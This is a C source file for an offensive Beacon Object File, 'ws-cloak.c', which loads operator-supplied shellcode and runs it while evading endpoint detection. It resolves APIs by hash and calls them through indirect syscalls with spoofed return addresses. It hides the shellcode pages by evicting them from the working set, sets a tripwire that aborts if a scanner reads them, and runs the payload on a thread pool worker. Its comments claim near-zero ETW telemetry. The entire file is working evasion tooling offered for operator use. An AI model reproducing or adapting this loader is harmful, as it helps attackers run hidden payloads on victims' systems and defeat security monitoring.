/*
 * ws-cloak.c -- Working set cloaking for local shellcode execution.
 *
 * Novel primitive chain discovered through original reverse engineering on
 * Windows 11 Pro Build 26300 (ntoskrnl.exe, BN MCP):
 *
 *   1. NtAllocateVirtualMemory (RW) -> write shellcode ->
 *      NtProtectVirtualMemory (RX)   -- standard W^X compliant staging.
 *
 *   2. NtSetInformationVirtualMemory(VmPagePriorityInformation, class 1)
 *      sets lowest page priority (0) for shellcode pages, making them
 *      first candidates for eviction by the memory manager.
 *
 *   3. NtSetInformationVirtualMemory(VmRemoveFromWorkingSetInformation,
 *      class 7) evicts shellcode pages from the process working set.
 *      Pages move to the standby list at priority 0.  After eviction:
 *      - QueryWorkingSetEx reports Valid=0 for these pages
 *      - Pages may be compressed by the MemCompression process
 *      - Physical memory forensics cannot easily locate them
 *
 *   4. NtSetInformationVirtualMemory(VmPageDirtyStateInformation, class 3)
 *      resets access/dirty bits to establish a tamper detection baseline.
 *      After sleep, re-queries: if any bit is set, an external scanner
 *      (EDR ReadProcessMemory, etc.) accessed the pages -> abort.
 *
 *   5. Execution via TpAllocWork thread pool callback -- uses an existing
 *      worker thread, generates no thread creation events.  Page fault
 *      transparently restores pages from standby on access.
 *
 *   6. Immediate re-eviction after execution hides shellcode between runs.
 *
 * ETW-TI event summary (entire chain):
 *   NtAllocateVirtualMemory (RW)   : ALLOCVM_LOCAL (1 event, benign)
 *   NtProtectVirtualMemory (RX)    : PROTECTEXECVM_LOCAL (1 event)
 *   NtSetInformationVirtualMemory  : NONE (all 3 classes: 0 events)
 *   TpAllocWork/TpPostWork         : NONE (existing thread pool)
 *   NtFreeVirtualMemory            : NONE
 *   ---
 *   TOTAL: 2 ETW-TI events, both unavoidable for any local execution.
 *   Steps 4-10 (the novel chain) generate ZERO additional events.
 *
 * Args (operator):
 *   1. binary: raw x64 shellcode bytes
 *   2. int:    sleep duration in seconds (optional, default 5)
 *
 * x64 only.  Windows 10 1803+ / Windows 11.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "common/beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * DJB2 hash constants (computed offline, verified with djb2 reference)
 * ====================================================================== */

/* Functions specific to this chain (not in resolve.h) */
#define H_NtAllocateVirtualMemory        0x6793c34cu
#define H_NtProtectVirtualMemory         0x082962c8u
#define H_NtSetInformationVirtualMemory  0xe7aea539u
#define H_NtFreeVirtualMemory            0x471aa7e9u
#define H_NtDelayExecution               0x0a49084au

/* Thread pool exports (ntdll, not syscalls) */
#define H_TpAllocWork                    0x35829537u
#define H_TpPostWork                     0xc94fc392u
#define H_TpReleaseWork                  0xcb60d48du
#define H_TpWaitForWork                  0xa99e7428u

/* ======================================================================
 * Virtual memory information class constants
 * ====================================================================== */

#define VM_PAGE_PRIORITY_INFO   1
#define VM_PAGE_DIRTY_STATE     3
#define VM_REMOVE_FROM_WS       7

/* Page priority values */
#define MEM_PRIORITY_LOWEST     0

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "common/resolve.h"
#include "common/spoof.h"
#include "common/syscall.h"

/* ======================================================================
 * Structures
 * ====================================================================== */

typedef struct {
    PVOID  VirtualAddress;
    SIZE_T NumberOfBytes;
} BOF_MEM_RANGE;

/* Thread pool function typedefs (ntdll exports, not syscalls) */
typedef VOID (NTAPI *PTP_WORK_CB)(PVOID Instance, PVOID Context, PVOID Work);
typedef NTSTATUS (NTAPI *FN_TpAllocWork)(PVOID *Out, PTP_WORK_CB Cb,
                                         PVOID Ctx, PVOID Env);
typedef VOID (NTAPI *FN_TpPostWork)(PVOID Work);
typedef VOID (NTAPI *FN_TpReleaseWork)(PVOID Work);
typedef VOID (NTAPI *FN_TpWaitForWork)(PVOID Work, BOOLEAN CancelPending);

/* ======================================================================
 * cli4bofs EAX zeroing -- volatile prevents dead-store elimination
 * ====================================================================== */

static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency -- prevent compiler memcpy/memset calls)
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * Dirty state buffer size -- stack allocated, covers up to ~8 MB sc
 *
 * Layout: { ULONG Flags; BYTE Bitmap[]; }
 *   Flags = 0x0 : query only
 *   Flags = 0x1 : query + reset dirty/accessed bits
 *   Bitmap: 1 bit per page, ceil(pageCount/8) bytes
 * ====================================================================== */

#define DIRTY_BUF_MAX 256

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* ---- Null-args guard (MUST precede all BeaconData* calls) ------- */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else

    /* ---- Local variables -------------------------------------------- */
    datap         parser;
    char         *sc_buf    = NULL;     /* shellcode bytes               */
    int           sc_len    = 0;
    int           sleep_sec = 5;        /* default sleep duration        */

    PVOID         ntdll     = NULL;

    /* Syscall entries */
    SC_ENTRY      sce_alloc;            /* NtAllocateVirtualMemory       */
    SC_ENTRY      sce_prot;             /* NtProtectVirtualMemory        */
    SC_ENTRY      sce_siv;              /* NtSetInformationVirtualMemory */
    SC_ENTRY      sce_free;             /* NtFreeVirtualMemory           */
    SC_ENTRY      sce_delay;            /* NtDelayExecution              */
    SC_ENTRY      sce_cl;               /* NtClose                       */

    /* Thread pool function pointers (exports, not syscalls) */
    FN_TpAllocWork    pTpAllocWork   = NULL;
    FN_TpPostWork     pTpPostWork    = NULL;
    FN_TpReleaseWork  pTpReleaseWork = NULL;
    FN_TpWaitForWork  pTpWaitForWork = NULL;

    /* Memory management state */
    PVOID         base      = NULL;
    SIZE_T        allocSize = 0;
    SIZE_T        protSize  = 0;
    SIZE_T        freeSize  = 0;
    DWORD         oldProt   = 0;
    NTSTATUS      st;

    /* Working set manipulation */
    BOF_MEM_RANGE range;
    ULONG         priority;
    ULONG         pageCount;
    ULONG         bitmapSize;
    ULONG         dirtyBufSize;
    BYTE          dirtyBuf[DIRTY_BUF_MAX];
    int           tampered;
    int           dirty_ok  = 0;        /* whether dirty state API works */
    ULONG         idx;

    /* Sleep */
    LARGE_INTEGER delay;

    /* Thread pool work item */
    PVOID         work = NULL;

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    sc_buf = BeaconDataExtract(&parser, &sc_len);

    if (!sc_buf || sc_len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    /* Optional sleep duration in seconds (default 5) */
    if (BeaconDataLength(&parser) >= 4) {
        sleep_sec = BeaconDataInt(&parser);
    }
    if (sleep_sec <= 0) sleep_sec = 5;

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (Hell's Hall SSN + function address) ---- */
    if (!sc_resolve(ntdll, H_NtAllocateVirtualMemory,       &sce_alloc) ||
        !sc_resolve(ntdll, H_NtProtectVirtualMemory,        &sce_prot)  ||
        !sc_resolve(ntdll, H_NtSetInformationVirtualMemory, &sce_siv)   ||
        !sc_resolve(ntdll, H_NtFreeVirtualMemory,           &sce_free)  ||
        !sc_resolve(ntdll, H_NtDelayExecution,              &sce_delay) ||
        !sc_resolve(ntdll, H_NtClose,                       &sce_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Thread pool function resolution (exports, not syscalls) --- */
    pTpAllocWork   = (FN_TpAllocWork)  resolve_export(ntdll, H_TpAllocWork);
    pTpPostWork    = (FN_TpPostWork)   resolve_export(ntdll, H_TpPostWork);
    pTpReleaseWork = (FN_TpReleaseWork)resolve_export(ntdll, H_TpReleaseWork);
    pTpWaitForWork = (FN_TpWaitForWork)resolve_export(ntdll, H_TpWaitForWork);

    if (!pTpAllocWork || !pTpPostWork || !pTpReleaseWork || !pTpWaitForWork) {
        BeaconPrintf(CALLBACK_ERROR, "TP resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sce_cl.fn_addr);

    /* ================================================================
     * STEP 1: NtAllocateVirtualMemory -- allocate RW pages
     *
     * Benign allocation: MEM_COMMIT|MEM_RESERVE with PAGE_READWRITE.
     * ETW-TI: ALLOCVM_LOCAL (1 event, benign -- RW, no exec flag)
     * ================================================================ */
    allocSize = ((SIZE_T)sc_len + 0xFFF) & ~(SIZE_T)0xFFF;
    base = NULL;

    st = ISYSCALL6(&sce_alloc,
        (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess()         */
        &base,                               /* BaseAddress (out)          */
        (ULONG_PTR)0,                       /* ZeroBits                   */
        &allocSize,                          /* RegionSize (in/out)        */
        (ULONG)(0x3000),                    /* MEM_COMMIT | MEM_RESERVE   */
        (ULONG)(0x04));                     /* PAGE_READWRITE             */
    if (st != 0 || !base) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * STEP 2: Write shellcode into RW pages (memory copy, zero IRPs)
     * ================================================================ */
    bof_cpy((volatile BYTE *)base, (const BYTE *)sc_buf, (SIZE_T)sc_len);

    /* ================================================================
     * STEP 3: NtProtectVirtualMemory -- flip RW -> RX (W^X maintained)
     *
     * ETW-TI: PROTECTEXECVM_LOCAL (1 event, unavoidable for local exec)
     * No page is ever simultaneously writable and executable.
     * ================================================================ */
    protSize = allocSize;

    st = ISYSCALL5(&sce_prot,
        (HANDLE)(LONG_PTR)-1,
        &base,
        &protSize,
        (ULONG)(0x20),                      /* PAGE_EXECUTE_READ          */
        &oldProt);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * STEP 4: Set lowest page priority (class 1)
     *
     * Pages at priority 0 are first candidates for eviction by the
     * memory manager and first to be repurposed from the standby list.
     * ETW-TI: NONE
     * ================================================================ */
    range.VirtualAddress = base;
    range.NumberOfBytes  = allocSize;
    priority = MEM_PRIORITY_LOWEST;         /* 0 */

    st = ISYSCALL6(&sce_siv,
        (HANDLE)(LONG_PTR)-1,
        (ULONG_PTR)VM_PAGE_PRIORITY_INFO,   /* class 1                    */
        (ULONG_PTR)1,                       /* NumberOfEntries            */
        &range,
        &priority,
        (ULONG)sizeof(ULONG));
    if (st != 0) {
        /* Non-fatal: continue even if priority setting fails.
         * Pages will simply evict at normal priority. */
    }

    /* ================================================================
     * STEP 5: Evict from working set (class 7)
     *
     * Pages move to the standby list.  Transition PTEs replace valid
     * PTEs.  QueryWorkingSetEx reports Valid=0.  Pages may be
     * compressed by the MemCompression process, further obscuring
     * content from physical memory analysis.
     * ETW-TI: NONE
     * ================================================================ */
    st = ISYSCALL6(&sce_siv,
        (HANDLE)(LONG_PTR)-1,
        (ULONG_PTR)VM_REMOVE_FROM_WS,       /* class 7                    */
        (ULONG_PTR)1,
        &range,
        (PVOID)NULL,
        (ULONG)0);
    if (st != 0) {
        /* Non-fatal: pages remain in working set but chain continues. */
    }

    /* ================================================================
     * STEP 6: Reset dirty/access bits -- tamper detection baseline
     *         (class 3)
     *
     * Clears the accessed/dirty state for the shellcode page range.
     * After sleep, we re-query: if any bit is set, an external entity
     * (EDR scanner via ReadProcessMemory, etc.) accessed the pages.
     * ETW-TI: NONE
     * ================================================================ */
    pageCount    = (ULONG)(allocSize / 0x1000);
    bitmapSize   = (pageCount + 7) / 8;
    dirtyBufSize = sizeof(ULONG) + bitmapSize;

    if (dirtyBufSize <= DIRTY_BUF_MAX) {
        bof_zero((volatile BYTE *)dirtyBuf, dirtyBufSize);
        *(ULONG *)dirtyBuf = 0x1;           /* Flags: query + reset       */

        st = ISYSCALL6(&sce_siv,
            (HANDLE)(LONG_PTR)-1,
            (ULONG_PTR)VM_PAGE_DIRTY_STATE,  /* class 3                    */
            (ULONG_PTR)1,
            &range,
            dirtyBuf,
            dirtyBufSize);

        if (st == 0) {
            dirty_ok = 1;                    /* tamper detection armed      */
        }
        /* st != 0: tamper detection unavailable, continue without it */
    }

    /* ================================================================
     * STEP 7: Sleep -- pages sit on standby list at lowest priority
     *
     * During sleep:
     *   - Pages are invisible to QueryWorkingSetEx (Valid=0)
     *   - Pages may be compressed by MemCompression
     *   - If an EDR accesses pages (ReadProcessMemory), a soft page
     *     fault restores them and sets the accessed bit
     * ETW-TI: NONE
     * ================================================================ */
    delay.QuadPart = -((LONGLONG)sleep_sec * 10000000LL);
    ISYSCALL2(&sce_delay, (BOOLEAN)FALSE, &delay);

    /* ================================================================
     * STEP 8: Check tamper tripwire (class 3, query only)
     *
     * If any page was accessed during sleep, the bitmap will show it.
     * Decision: abort if tampered, proceed if clean or if the dirty
     * state API is unavailable (graceful degradation).
     * ETW-TI: NONE
     * ================================================================ */
    tampered = 0;

    if (dirty_ok && dirtyBufSize <= DIRTY_BUF_MAX) {
        bof_zero((volatile BYTE *)dirtyBuf, dirtyBufSize);
        *(ULONG *)dirtyBuf = 0x0;           /* Flags: query only          */

        st = ISYSCALL6(&sce_siv,
            (HANDLE)(LONG_PTR)-1,
            (ULONG_PTR)VM_PAGE_DIRTY_STATE,  /* class 3                    */
            (ULONG_PTR)1,
            &range,
            dirtyBuf,
            dirtyBufSize);

        if (st == 0) {
            /* Check bitmap (starts after ULONG Flags field) */
            for (idx = 0; idx < bitmapSize; idx++) {
                if (dirtyBuf[sizeof(ULONG) + idx]) {
                    tampered = 1;
                    break;
                }
            }
        }
        /* If query failed (st != 0), skip tamper check -- proceed. */
    }

    if (tampered) {
        BeaconPrintf(CALLBACK_ERROR, "tamper detected");
        goto cleanup;
    }

    /* ================================================================
     * STEP 9: Execute shellcode via thread pool work callback
     *
     * TpAllocWork + TpPostWork queues a work item to the default
     * thread pool.  Shellcode executes in an existing worker thread.
     * Page fault transparently restores pages from standby on access.
     *
     * No new thread creation.  No APC queuing.
     * No context manipulation.
     * ETW-TI: NONE (uses existing pool thread)
     * ================================================================ */
    work = NULL;
    st = pTpAllocWork(&work, (PTP_WORK_CB)base, NULL, NULL);
    if (st != 0 || !work) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    pTpPostWork(work);
    pTpWaitForWork(work, FALSE);
    pTpReleaseWork(work);
    work = NULL;

    /* ================================================================
     * STEP 10: Re-evict shellcode pages after execution (class 7)
     *
     * Hides shellcode pages again between execution completion and
     * memory release.
     * ETW-TI: NONE
     * ================================================================ */
    ISYSCALL6(&sce_siv,
        (HANDLE)(LONG_PTR)-1,
        (ULONG_PTR)VM_REMOVE_FROM_WS,
        (ULONG_PTR)1,
        &range,
        (PVOID)NULL,
        (ULONG)0);

    BeaconPrintf(CALLBACK_OUTPUT, "ok %d", sc_len);

    /* ---- Fall through to cleanup ----------------------------------- */

cleanup:
    /* ================================================================
     * STEP 11: Release memory (NtFreeVirtualMemory with MEM_RELEASE)
     * ================================================================ */
    if (work) {
        pTpReleaseWork(work);
    }
    if (base) {
        freeSize = 0;
        ISYSCALL4(&sce_free,
            (HANDLE)(LONG_PTR)-1,
            &base,
            &freeSize,
            (ULONG)0x8000);                 /* MEM_RELEASE                */
    }
    g_init = 0;

#endif /* _WIN64 */
}
